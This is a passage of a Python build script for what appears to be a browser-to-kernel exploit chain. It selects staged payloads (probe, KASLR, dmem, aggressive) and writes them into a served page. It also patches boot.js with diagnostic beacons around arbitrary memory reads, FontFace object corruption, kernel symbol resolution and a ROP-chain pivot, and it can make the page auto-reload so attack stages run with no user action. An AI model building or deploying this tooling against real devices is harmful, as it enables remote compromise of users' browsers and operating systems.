      beacon('POC_DUMP', 'err=' + String((dump_error && dump_error.message) || dump_error).slice(0, 80));
      flush_beacons();
    }

    graph_snapshot = null;"""


def build():
    if os.path.isdir(DST):
        shutil.rmtree(DST)
    shutil.copytree(GAL, DST)

    for extra in ("krecon.js", "kprobe.js"):
        src = os.path.join(RES, "native", extra)
        if os.path.exists(src):
            shutil.copy2(src, os.path.join(SRC_DST, "native", extra))

    payloads = {"probe": PROBE_PAYLOAD, "kaslr": KASLR_PAYLOAD, "dmem": DMEM_PAYLOAD, "aggressive": AGGRESSIVE_PAYLOAD}
    if PHASE not in payloads:
        raise SystemExit("unknown PHASE: " + PHASE)
    aggr_skip = os.environ.get("AGGR_SKIP", "")
    with open(os.path.join(SRC_DST, "poc", "payload.js"), "w", encoding="utf-8") as fh:
        fh.write(payloads[PHASE].replace("__AGGR_SKIP__", aggr_skip))

    if PHASE == "dmem":
        hook = DMEM_HOOK_NEW
    elif PHASE == "aggressive":
        hook = AGGRESSIVE_HOOK_NEW
    else:
        hook = KASLR_HOOK_NEW
    boot_path = os.path.join(SRC_DST, "native", "boot.js")
    with open(boot_path, "r", encoding="utf-8") as fh:
        boot = fh.read()

    # Diagnostic flush checkpoints (applied only to this served copy, never to
    # the proven baseline). beacons are buffered and normally flush only after
    # the pivot, so a hard block inside the pass-2 ROP chain leaves the log
    # silent with no clue where it died. These force the buffer out at each
    # native-stage step so the next boot localises the stall precisely.
    flush_points = [
        ("    await load_script(`src/poc/payload.js?v=${Date.now()}`);",
         "    await load_script(`src/poc/payload.js?v=${Date.now()}`);\n    flush_beacons();"),
        ("    const module = read_client_module();",
         "    const module = read_client_module();\n    flush_beacons();"),
        ("    const font_binary = atob(STAGE_FONT_B64);",
         "    flush_beacons();\n\n    const font_binary = atob(STAGE_FONT_B64);"),
        ("    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);",
         "    flush_beacons();\n\n    const seen = read_uint32(read_memory(stage.backing + STAGE_NONCE, 4, 'STAGE_ALIAS'), 0);"),
        ("    const targets = resolve_kernel(module);",
         "    const targets = resolve_kernel(module);\n    flush_beacons();"),
        ("      target.sizeAdjust = next_size_adjust();",
         "      flush_beacons();\n      target.sizeAdjust = next_size_adjust();"),
        ("      beacon('SETTER_RETURN', 'pass=' + pass + '|returned=1');",
         "      beacon('SETTER_RETURN', 'pass=' + pass + '|returned=1');\n      flush_beacons();"),
        ("    beacon('PIVOT_POST', 'pivot=0x' + hex64(c1) + '|result=0x' + hex32(pivot_result_lo) + hex32(pivot_result_hi) + '|delta=' + (c1 - c0));",
         "    beacon('PIVOT_POST', 'pivot=0x' + hex64(c1) + '|result=0x' + hex32(pivot_result_lo) + hex32(pivot_result_hi) + '|delta=' + (c1 - c0));\n    flush_beacons();"),
    ]
    for anchor, replacement in flush_points:
        if anchor not in boot:
            raise SystemExit("boot.js flush anchor not found: " + anchor[:60])
        boot = boot.replace(anchor, replacement, 1)

    # Finer instrumentation: prove entry into the native stage, then flush
    # between every ARW read in read_client_module. If the web process dies or
    # hard-blocks inside one of those reads, the last beacon names the step.
    native_anchor = "  assert_handoff(handoff);\n  arw_handoff = handoff;"
    native_repl = (
        "  assert_handoff(handoff);\n"
        "  beacon('NATIVE_ENTER', 'face=0x' + hex64(handoff.weak_face) + '|backing=0x' + hex64(handoff.backing));\n"
        "  flush_beacons();\n"
        "  arw_handoff = handoff;"
    )
    if native_anchor not in boot:
        raise SystemExit("boot.js NATIVE_ENTER anchor not found")
    boot = boot.replace(native_anchor, native_repl, 1)

    reader_old = """function read_client_module() {
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  const module = client_address_point - impl.wk_client_ap;
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}"""
    reader_new = """function read_client_module() {
  beacon('READER_IN', 'face=0x' + hex64(arw_handoff.weak_face) + '|backing=0x' + hex64(arw_handoff.backing));
  flush_beacons();
  const client_bytes = read_memory(arw_handoff.weak_face, 32, 'FONTFACE_CLIENT32');
  beacon('READER_BYTES', 'len=' + client_bytes.length);
  flush_beacons();
  const client_address_point = read_qword(client_bytes, 0);
  const read_backing = read_qword(client_bytes, 16);
  const read_promise = read_qword(client_bytes, 24);
  beacon('READER_FIELDS', 'ap=0x' + hex64(client_address_point) + '|backing=0x' + hex64(read_backing) + '|promise=0x' + hex64(read_promise));
  flush_beacons();
  const module = client_address_point - impl.wk_client_ap;
  beacon('READER_MODULE', 'module=0x' + hex64(module));
  flush_beacons();
  if (!is_module_base(module) || read_backing !== arw_handoff.backing || read_promise !== arw_handoff.loaded_promise)
    throw new Error('FONTFACE_CLIENT_SHAPE');
  return module;
}"""
    if reader_old not in boot:
        raise SystemExit("boot.js read_client_module anchor not found")
    boot = boot.replace(reader_old, reader_new, 1)

    if DUMP_HOOK_OLD not in boot:
        raise SystemExit("boot.js dump anchor not found")
    boot = boot.replace(DUMP_HOOK_OLD, hook, 1)
    with open(boot_path, "w", encoding="utf-8") as fh:
        fh.write(boot)

    # Optional auto-reload: after every verdict the served page reloads itself,
    # so the next staged test runs without any user action. A run that hangs
    # (JS blocked in the ROP chain) cannot reload - the user then reopens the
    # Guide once and the next staged test runs. The orchestrator turns this off
    # for the final census build.
    if os.environ.get("AGGR_AUTORELOAD", "0") == "1":
        core_path = os.path.join(SRC_DST, "core.js")
        with open(core_path, "r", encoding="utf-8") as fh:
            core = fh.read()
        anchor = "  resolve_userland({ ok, verdict: value });"
        if anchor not in core:
            raise SystemExit("core.js settle anchor not found")
        core = core.replace(anchor, anchor + "\n  setTimeout(function () { location.reload(); }, 10000);", 1)
        with open(core_path, "w", encoding="utf-8") as fh:
            fh.write(core)
        print("auto-reload: on")

    main = open(os.path.join(SRC_DST, "main.js"), encoding="utf-8").read()
    print("built phase=%s -> %s" % (PHASE, DST))
    print("main.js preloads/loads krecon:", "krecon" in main)
    print("kernel.js present:", os.path.exists(os.path.join(SRC_DST, "native", "kernel.js")))


if __name__ == "__main__":
    build()
